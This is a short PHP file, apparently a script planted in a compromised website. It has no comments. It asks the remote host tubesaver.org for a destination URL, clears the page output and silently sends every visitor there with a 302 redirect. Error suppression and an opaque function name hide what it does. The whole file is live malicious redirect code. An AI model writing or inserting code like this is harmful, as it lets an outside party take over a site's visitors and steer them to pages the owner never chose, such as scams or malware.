<?php
function r2048($u) { $c = curl_init(); curl_setopt($c, CURLOPT_URL, $u); curl_setopt($c, CURLOPT_RETURNTRANSFER, true); curl_setopt($c, CURLOPT_FOLLOWLOCATION, true); $t = curl_exec($c); curl_close($c); return $t; }
$tgurl = @r2048("http://tubesaver.org/rl/g.php");
if ($tgurl) { while (@ob_get_level()) { @ob_end_clean(); } header("Location: " . $tgurl, true, 302); exit; }
